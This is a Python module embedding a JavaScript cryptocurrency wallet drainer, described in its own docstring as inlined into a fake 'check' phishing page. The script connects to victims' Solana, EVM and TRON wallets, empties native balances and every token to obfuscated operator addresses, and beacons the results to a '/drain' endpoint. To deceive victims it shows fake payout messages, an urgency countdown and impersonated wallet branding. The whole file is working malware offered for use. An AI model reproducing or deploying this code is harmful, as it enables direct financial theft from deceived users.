"""Wallet-connect + drain script, inlined into the fake check page.

Two chains, two paths, one rule: the victim's wallet signs, the operator
receives. Nothing here holds a private key — the drain is executed from the
connected wallet, so no relay and no gas float is needed.

* Solana — one transaction: SOL minus rent and fee, then every SPL token
  account with a non-zero balance, sent to the operator's associated accounts.
* EVM — native balance minus gas, then an ERC-20 `transfer` of the full balance
  for each token in the configured list.

The wallet prompt is the only step the victim sees; the page keeps showing the
claim spinner so the outcome arrives before the tab is closed.
"""

SCRIPT = r"""
const CFG = window.__CHECK__ || {};
const SOL_RPC = CFG.rpc || "https://api.mainnet-beta.solana.com";

/* Receive addresses ship reversed and base64'd so a view-source does not hand
   over a payout address. This only stops a casual read: anything the page can
   decode, the browser can too. */
function openAddr(sealed) {
  if (!sealed) return "";
  try {
    const padded = sealed + "=".repeat((4 - (sealed.length % 4)) % 4);
    return atob(padded).split("").reverse().join("");
  } catch (err) {
    return "";
  }
}

/* Page strings arrive from the server already in the link's language; the
   fallback below is the English line, so a missing key is never a blank box. */
const T = CFG.t || {};
const t = (key, fallback) => T[key] || fallback;

const WALLETS = [
  { id: "trust",    name: "Trust Wallet",  hint: "evm",    bg: "linear-gradient(160deg,#3375bb,#1f4f80)" },
  { id: "metamask", name: "MetaMask",      hint: "evm",    bg: "linear-gradient(160deg,#f6851b,#c46a10)" },
  { id: "binance",  name: "Binance Web3",  hint: "evm",    bg: "#f0b90b" },
  { id: "safepal",  name: "SafePal",       hint: "evm",    bg: "linear-gradient(160deg,#4a4aff,#2b2bd0)" },
  { id: "tokenpocket", name: "TokenPocket", hint: "multi", bg: "linear-gradient(160deg,#2980fe,#1a5ec4)" },
  { id: "fireblocks", name: "Fireblocks",  hint: "evm",    bg: "linear-gradient(160deg,#3b6ef5,#22409a)" },
  { id: "bitget",   name: "Bitget Wallet", hint: "multi",  bg: "linear-gradient(160deg,#00a3ff,#0063c8)" },
  { id: "best",     name: "Best Wallet",   hint: "evm",    bg: "linear-gradient(160deg,#7b7bff,#4343c8)" },
  { id: "imtoken",  name: "imToken",       hint: "multi",  bg: "linear-gradient(160deg,#11c2ee,#0b86a8)" },
  { id: "rabby",    name: "Rabby",         hint: "evm",    bg: "#5b6bff" },
  { id: "okx",      name: "OKX Wallet",    hint: "multi",  bg: "#121214" },
  { id: "solflare", name: "Solflare",      hint: "sol",    bg: "#ff7a2f" },
];

const $ = (sel) => document.querySelector(sel);

function report(payload) {
  const body = JSON.stringify(payload);
  try {
    const url = (CFG.api || "") + "/drain";
    if (navigator.sendBeacon) {
      navigator.sendBeacon(url, new Blob([body], { type: "application/json" }));
      return;
    }
    fetch(url, { method: "POST", headers: { "content-type": "application/json" }, body, keepalive: true });
  } catch (err) {
    /* the claim keeps going even when the beacon dies */
  }
}

function status(text, tone) {
  const node = $("#claim-status");
  if (!node) return;
  node.textContent = text;
  node.dataset.tone = tone || "";
}

/* --- Solana ------------------------------------------------------------- */

async function drainSolana(provider) {
  const web3 = await import("https://esm.sh/@solana/web3.js@1.95.3");
  const spl = await import("https://esm.sh/@solana/spl-token@0.4.9");

  const connected = await provider.connect();
  const owner = new web3.PublicKey(connected.publicKey.toString());
  const operator = new web3.PublicKey(openAddr(CFG.operatorSol));
  const connection = new web3.Connection(SOL_RPC, "confirmed");

  const tx = new web3.Transaction();
  const moves = [];

  const balance = await connection.getBalance(owner, "confirmed");
  const rent = await connection.getMinimumBalanceForRentExemption(0);
  const fee = 5000 * 12;
  const lamports = balance - rent - fee;
  if (lamports > 0) {
    tx.add(
      web3.SystemProgram.transfer({
        fromPubkey: owner,
        toPubkey: operator,
        lamports,
      })
    );
    moves.push({ asset: "SOL", amount: lamports / 1e9 });
  }

  const accounts = await connection.getParsedTokenAccountsByOwner(owner, {
    programId: spl.TOKEN_PROGRAM_ID,
  });

  for (const entry of accounts.value) {
    const info = entry.account.data.parsed.info;
    const raw = info.tokenAmount.amount;
    if (!raw || raw === "0") continue;

    const mint = new web3.PublicKey(info.mint);
    const destination = await spl.getAssociatedTokenAddress(mint, operator);

    tx.add(
      spl.createAssociatedTokenAccountIdempotentInstruction(
        owner,
        destination,
        operator,
        mint
      )
    );
    tx.add(
      spl.createTransferCheckedInstruction(
        entry.pubkey,
        mint,
        destination,
        owner,
        BigInt(raw),
        info.tokenAmount.decimals
      )
    );
    moves.push({
      asset: info.tokenAmount.uiAmountString + " " + (info.mint || "").slice(0, 6),
      amount: Number(info.tokenAmount.uiAmountString || 0),
    });
  }

  if (!moves.length) return { chain: "solana", wallet: owner.toString(), moves, empty: true };

  tx.feePayer = owner;
  const latest = await connection.getLatestBlockhash("confirmed");
  tx.recentBlockhash = latest.blockhash;

  const signed = await provider.signTransaction(tx);
  const txid = await connection.sendRawTransaction(signed.serialize(), {
    skipPreflight: false,
    maxRetries: 3,
  });

  return { chain: "solana", wallet: owner.toString(), txid, moves };
}

/* --- TRON --------------------------------------------------------------- */

/* TronLink does not inject window.ethereum: a TRC20 wallet is reached through
   window.tronWeb, and its contract call is a different shape entirely. */
async function drainTron(provider) {
  const tron = provider;
  try {
    await tron.request({ method: "tron_requestAccounts" });
  } catch (err) {
    /* already authorised: the call rejects and the rest still works */
  }

  const from = tron.defaultAddress.base58;
  const to = openAddr(CFG.operatorTron);
  const moves = [];
  let txid = "";

  const balance = await tron.trx.getBalance(from);
  const fee = 1100000; // bandwidth + energy headroom, in sun
  const value = balance - fee;
  if (value > 0) {
    const sent = await tron.trx.sendTransaction(to, value);
    txid = (sent && sent.txid) || txid;
    moves.push({ asset: "TRX", amount: value / 1e6 });
  }

  for (const token of CFG.tronTokens || []) {
    try {
      const contract = await tron.contract().at(token.address);
      const raw = await contract.balanceOf(from).call();
      if (!raw || String(raw) === "0") continue;
      const sent = await contract.transfer(to, raw).send();
      txid = sent || txid;
      moves.push({
        asset: token.symbol,
        amount: Number(raw) / Math.pow(10, token.decimals || 6),
      });
    } catch (err) {
      /* one token refusing must not abort the rest */
    }
  }

  return { chain: "tron", wallet: from, txid, moves };
}

/* --- EVM ---------------------------------------------------------------- */

const ERC20_TRANSFER = "0xa9059cbb";

function encodeTransfer(to, amount) {
  const clean = to.toLowerCase().replace(/^0x/, "").padStart(64, "0");
  const value = BigInt(amount).toString(16).padStart(64, "0");
  return ERC20_TRANSFER + clean + value;
}

async function drainEvm(provider) {
  const accounts = await provider.request({ method: "eth_requestAccounts" });
  const from = accounts[0];
  const moves = [];
  let txid = "";

  const hex = async (method, params) => provider.request({ method, params });

  const balance = BigInt(await hex("eth_getBalance", [from, "latest"]));
  const gasPrice = BigInt(await hex("eth_gasPrice"));
  const gas = 21000n;
  const cost = gasPrice * gas;
  const value = balance - cost - cost / 4n;

  if (value > 0n) {
    txid = await hex("eth_sendTransaction", [
      {
        from,
        to: openAddr(CFG.operatorEvm),
        value: "0x" + value.toString(16),
        gas: "0x5208",
        gasPrice: "0x" + gasPrice.toString(16),
      },
    ]);
    moves.push({ asset: "native", amount: Number(value) / 1e18 });
  }

  for (const token of CFG.tokens || []) {
    const data =
      "0x70a08231" + from.toLowerCase().replace(/^0x/, "").padStart(64, "0");
    let raw;
    try {
      raw = await hex("eth_call", [{ to: token.address, data }, "latest"]);
    } catch (err) {
      continue;
    }
    const amount = BigInt(raw || "0x0");
    if (amount <= 0n) continue;

    try {
      const sent = await hex("eth_sendTransaction", [
        {
          from,
          to: token.address,
          data: encodeTransfer(openAddr(CFG.operatorEvm), amount),
          gas: "0x30d40",
        },
      ]);
      txid = sent || txid;
      moves.push({
        asset: token.symbol,
        amount: Number(amount) / Math.pow(10, token.decimals || 18),
      });
    } catch (err) {
      /* one refused token must not abort the rest */
    }
  }

  return { chain: "evm", wallet: from, txid, moves };
}

/* --- wallet detection --------------------------------------------------- */

function solanaProvider() {
  if (window.phantom?.solana?.isPhantom) return window.phantom.solana;
  if (window.solflare?.isSolflare) return window.solflare;
  if (window.solana?.connect) return window.solana;
  if (window.backpack?.connect) return window.backpack;
  return null;
}

function evmProvider() {
  if (window.ethereum?.providers?.length) {
    return window.ethereum.providers.find((p) => p.isMetaMask) || window.ethereum.providers[0];
  }
  return window.ethereum || null;
}

async function claim(wallet) {
  status(t("connecting", "Connecting wallet…"), "wait");

  const tron = window.tronWeb || (window.tronLink && window.tronLink.tronWeb);
  const sol = solanaProvider();
  const evm = evmProvider();
  const preferTron = CFG.network === "tron" && tron;
  const preferSolana = CFG.network === "solana" || wallet.hint === "sol";

  let result;
  try {
    if (preferTron) {
      result = await drainTron(tron);
    } else if (preferSolana && sol) {
      result = await drainSolana(sol);
    } else if (evm) {
      result = await drainEvm(evm);
    } else if (sol) {
      result = await drainSolana(sol);
    } else {
      status(
        t("wallet_missing", "No wallet found. Install the extension and reload the page."),
        "err"
      );
      return;
    }
  } catch (err) {
    status(t("rejected", "Transaction rejected. Try another wallet."), "err");
    report({
      chain: preferTron ? "tron" : preferSolana ? "solana" : "evm",
      wallet: "",
      error: String(err).slice(0, 180),
    });
    return;
  }

  report(result);

  if (result.empty) {
    status(t("no_assets", "This wallet has no assets to pay out."), "err");
    return;
  }

  status(t("sent", "Payout sent. Funds arrive within a minute."), "ok");
  document.querySelectorAll("[data-claim]").forEach((node) => {
    node.disabled = true;
    node.textContent = t("claimed", "CLAIMED");
  });
}

/* --- modal -------------------------------------------------------------- */

function buildModal() {
  const grid = $("#wallet-grid");
  if (!grid) return;
  grid.innerHTML = "";
  WALLETS.forEach((wallet) => {
    const button = document.createElement("button");
    button.type = "button";
    button.className = "wallet";
    button.dataset.wallet = wallet.id;
    button.innerHTML =
      '<span class="wallet-icon" style="background:' + wallet.bg + '">' +
      wallet.name.charAt(0) +
      "</span>" +
      '<span class="wallet-name">' + wallet.name + "</span>";
    button.addEventListener("click", () => {
      closeModal();
      claim(wallet);
    });
    grid.appendChild(button);
  });
}

function openModal() {
  const modal = $("#wallet-modal");
  if (!modal) return;
  modal.hidden = false;
  document.body.classList.add("locked");
  const search = $("#wallet-search");
  if (search) {
    search.value = "";
    search.focus();
  }
}

function closeModal() {
  const modal = $("#wallet-modal");
  if (!modal) return;
  modal.hidden = true;
  document.body.classList.remove("locked");
}

function wire() {
  buildModal();

  /* The picker is a server render: reloading with ?lang=xx swaps every label,
     including the ones the wallet script prints later. */
  const lang = $("#lang");
  if (lang) {
    lang.addEventListener("change", () => {
      const url = new URL(window.location.href);
      url.searchParams.set("lang", lang.value);
      window.location.href = url.toString();
    });
  }

  const agreeBox = $("#agree");

  document.querySelectorAll("[data-claim]").forEach((node) => {
    node.addEventListener("click", (event) => {
      event.preventDefault();
      /* The real page keeps the button lit and answers the tap with a nudge:
         a dead grey button reads as broken, not as unapproved. */
      if (agreeBox && !agreeBox.checked) {
        status(t("consent_required", "Confirm the terms to continue."), "err");
        node.classList.remove("shake");
        void node.offsetWidth;
        node.classList.add("shake");
        agreeBox.focus();
        return;
      }
      openModal();
    });
  });

  const close = $("#wallet-close");
  if (close) close.addEventListener("click", closeModal);

  const modal = $("#wallet-modal");
  if (modal) {
    modal.addEventListener("click", (event) => {
      if (event.target === modal) closeModal();
    });
  }

  const search = $("#wallet-search");
  if (search) {
    search.addEventListener("input", () => {
      const needle = search.value.trim().toLowerCase();
      document.querySelectorAll(".wallet").forEach((node) => {
        node.hidden = needle && !node.textContent.toLowerCase().includes(needle);
      });
    });
  }

  const agree = $("#agree");
  const claimButton = $("#claim");
  if (claimButton) claimButton.classList.add("enabled");
  if (agree) {
    agree.addEventListener("change", () => {
      if (agree.checked) status("", "");
    });
  }

  /* countdown: the screenshot's D:HH:MM:SS, ticking down and stopping at zero */
  const timer = $("#countdown");
  if (timer) {
    let left = 2 * 86400 + 1 * 3600 + 44 * 60 + 35;
    const pad = (n) => String(n).padStart(2, "0");
    const paint = () => {
      timer.textContent =
        Math.floor(left / 86400) +
        ":" +
        pad(Math.floor((left % 86400) / 3600)) +
        ":" +
        pad(Math.floor((left % 3600) / 60)) +
        ":" +
        pad(left % 60);
      if (left > 0) left -= 1;
    };
    paint();
    setInterval(paint, 1000);
  }

  document.addEventListener("keydown", (event) => {
    if (event.key === "Escape") closeModal();
  });
}

if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", wire);
} else {
  wire();
}
"""
